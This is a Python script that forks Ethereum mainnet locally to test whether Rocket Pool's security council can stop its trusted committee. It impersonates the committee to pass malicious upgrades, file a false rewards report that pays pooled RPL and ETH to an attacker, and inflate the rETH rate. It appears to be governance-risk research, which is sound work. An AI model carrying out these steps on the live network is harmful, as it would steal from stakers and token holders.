# on a local anvil fork: can the security council stop Rocket Pool's committee, and is there an order it can't veto?
import subprocess,time,json,urllib.request,os
U=os.environ['FORK_URL']; P=8755; L=f'http://127.0.0.1:{P}'; B=26740000
def rpc(m,p):
    r=json.load(urllib.request.urlopen(urllib.request.Request(L,json.dumps({'jsonrpc':'2.0','id':1,'method':m,'params':p}).encode(),{'content-type':'application/json'}),timeout=300)); return r['result'] if 'result' in r else {'err':r['error']}
def cast(*a): return subprocess.run(['cast',*a],capture_output=True,text=True,check=True).stdout.strip()
def why(e):
    d=e['err'].get('data') or ''; 
    try: return bytes.fromhex(d[10:])[64:].rstrip(b'\0').decode()
    except Exception: return e['err'].get('message','')[:120]
def tx(f,to,d,gas=9000000):
    rpc('anvil_setBalance',[f,hex(10**20)]) if f!=ME else None; rpc('anvil_impersonateAccount',[f])
    h=rpc('eth_sendTransaction',[{'from':f,'to':to,'data':d,'gas':hex(gas)}])
    if isinstance(h,dict): return 'refused: '+why(h)
    for _ in range(3000):
        r=rpc('eth_getTransactionReceipt',[h])
        if r: break
        time.sleep(.1)
    if r['status']=='0x1': return 'done'
    e=rpc('eth_call',[{'from':f,'to':to,'data':d},'latest']); return 'refused: '+(why(e) if isinstance(e,dict) else 'out of gas')
call=lambda to,d:rpc('eth_call',[{'to':to,'data':d},'latest'])
num=lambda to,s,*a:int(call(to,cast('calldata',s,*a)),16)
def skip(s): rpc('evm_increaseTime',[s]); rpc('evm_mine',[])
ST='0x1d8f8f00cfa6758d7be78336684788fb0ee0fa46'; PR='0x1e94e6131ba5b4f193d2a1067517136c52ddf102'; TP='0xb0ec3f657ef43a615ab480fa8d5a53bf2c2f05d5'; UP='0x9290aa076a2f1418a4e414e3d83ae03ca8e1ad10'; SU='0x950baf0358164339114914169bf16754789b5dc4'; T='0xb8e783882b11ff4f6cef3c501ea0f4b960152cc9'; C='0x6c565af34f15de064b56afedf7b0f59c15bb20fe'; SS='0xc9d771aaf504f33bb3c8a7e67ea9f1881f837cff'
ME='0x00000000000000000000000000000000000a77ac'; RW='0xcba5951fc706fc783b7c142dae8576ebe29c41fd'; MD='0xe4e2612ee8d7fdc8518faea85770a3b9c886e2f5'; NB='0x1d9f14c6bfd8358b589964bad8665add248e9473'; RE='0xae78736cd615f374d3085123a210448e74fc6393'; RPL='0xd33526068d116ce69f19a9ee46f0bd304f21a51f'
p=subprocess.Popen(['anvil','--fork-url',U,'--fork-block-number',str(B),'--port',str(P),'--silent','--no-rate-limit','--timeout','60000'])
try:
    for _ in range(60):
        try: rpc('eth_blockNumber',[]); break
        except Exception: time.sleep(1)
    M=['0x'+call(T,cast('calldata','getMemberAt(uint256)',str(i)))[-40:] for i in range(5)]; rpc('anvil_setBalance',[ME,hex(10**19)])
    def propose(n,pay,m):
        r=tx(m,TP,cast('calldata','propose(string,bytes)',n,pay)); i=num(PR,'getTotal()'); print('  proposed',i,n,r); return i
    def passed(i): return [tx(m,TP,cast('calldata','vote(uint256,bool)',str(i),'true')) for m in M]
    print('## 1. Five members pass three kinds of upgrade and try the settings that set the council\'s wait')
    A1,A2='0x'+'0'*36+'bb01','0x'+'0'*36+'bb02'
    for a in (A1,A2): rpc('anvil_setCode',[a,'0x6001600155'])
    u=lambda ty,n,a:cast('calldata','proposalUpgrade(string,string,string,address)',ty,n,'abi',a)
    ids=[('new code for the minipools',u('upgradeContract','rocketMinipoolDelegate',A1)),('a new contract of his',u('addContract','attackerContract',A2)),('a new ABI',u('upgradeABI','rocketMinipoolDelegate','0x'+'0'*40))]
    sets=[('setting: upgrade.delay to 0',cast('calldata','proposalSettingUint(string,string,uint256)','rocketDAOProtocolSettingsSecurity','upgrade.delay','0')),('setting: upgradeveto.quorum to 2',cast('calldata','proposalSettingUint(string,string,uint256)','rocketDAOProtocolSettingsSecurity','upgradeveto.quorum',str(2*10**18)))]
    I=[(n,propose(n,x,M[j])) for j,(n,x) in enumerate(ids+sets)]; skip(7*86400+60)
    for n,i in I: print('  vote on',i,n,set(passed(i)))
    b=num(UP,'getTotal()')
    for n,i in I: print('  run',i,n,tx(ME,TP,cast('calldata','execute(uint256)',str(i))))
    q=num(UP,'getTotal()'); print('  upgrades now waiting:',list(range(b+1,q+1)),'the wait is still',num(SS,'getUpgradeDelay()'),'seconds')
    print('## 2. The council vetoes each')
    sn=rpc('evm_snapshot',[])
    for k in range(b+1,q+1):
        r=tx(C,SU,cast('calldata','proposeVeto(string,uint256)','veto',str(k))); i=num(PR,'getTotal()'); skip(12); v=tx(C,SU,cast('calldata','vote(uint256,bool)',str(i),'true')); e=tx(C,SU,cast('calldata','execute(uint256)',str(i))); print('  upgrade',k,'veto proposed',r,'voted',v,'run',e)
    print('  a member tries to veto:',tx(M[0],SU,cast('calldata','proposeVeto(string,uint256)','x',str(q))))
    skip(7*86400+60)
    for k in range(b+1,q+1): print('  after the wait a member runs upgrade',k,tx(M[0],UP,cast('calldata','execute(uint256)',str(k))))
    rpc('evm_revert',[sn]); print('## 3. Without a veto'); skip(7*86400+60)
    for k in range(b+1,q+1): print('  a member runs upgrade',k,tx(M[0],UP,cast('calldata','execute(uint256)',str(k))))
    print('## 4. What five members do without a veto or a wait: a false rewards report')
    E=num(RW,'getPendingETHRewards()'); V=num(RW,'getPendingVoterShare()'); R=num(RW,'getPendingRPLRewards()'); ix=num(RW,'getRewardIndex()'); bn=int(rpc('eth_blockNumber',[]),16)
    print('  the pool has',E/1e18,'ETH of the smoothing pool,',V/1e18,'ETH of the voters and',R/1e18,'RPL')
    print('  the attacker registers as a node:',tx(ME,cast('abi-encode','f(address)','0x'+call(ST,'0x21f8a721'+cast('keccak','contract.addressrocketNodeManager')[2:])[-40:])[-40:].rjust(42,'0').replace('00','0x',1),cast('calldata','registerNode(string)','Europe/Berlin')))
    R_=R*99//100; root=cast('keccak','0x'+ME[2:]+'0'*64+f'{R_:064x}{E:064x}{V:064x}')
    # the tree version decides the leaf: one with the voters' share
    sub=f'({ix},{bn-1},1,{root},1,{E},0,0,0,[0],[{R_}],[{E+V}])'
    sg='submitRewardSnapshot((uint256,uint256,uint256,bytes32,uint256,uint256,uint256,uint256,uint256,uint256[],uint256[],uint256[]))'
    b0=int(rpc('eth_getBalance',[ME,'latest']),16)
    for m in M: print('   ',m[:10],'reports',tx(m,RW,cast('calldata',sg,sub)))
    print('  the next report is now number',num(RW,'getRewardIndex()'),'(before:',str(ix)+')')
    print('  the attacker claims:',tx(ME,MD,cast('calldata','claim(address,(uint256,uint256,uint256,uint256,bytes32[])[])',ME,f'[({ix},{R_},{E},{V},[])]')))
    print('  he got',num(RPL,'balanceOf(address)',ME)/1e18,'RPL and',(int(rpc('eth_getBalance',[ME,'latest']),16)-b0)/1e18,'ETH')
    print('## 5. A false report of the rETH rate')
    te,rs=num(NB,'getTotalETHBalance()'),num(NB,'getTotalRETHSupply()'); bn=int(rpc('eth_blockNumber',[]),16); skip(86400)
    for pc in (3,1.9):
        x=[tx(m,NB,cast('calldata','submitBalances(uint256,uint256,uint256,uint256,uint256)',str(bn-(1 if pc==3 else 0)),'1',str(int(te*(1+pc/100))),str(te),str(rs))) for m in M]; print(f'  {pc}% up:',x[-1],'rate',num(RE,'getExchangeRate()')/1e18)
    print('  rETH holders can redeem at once from',num(RE,'getTotalCollateral()')/1e18,'ETH')
finally: p.terminate(); p.wait()
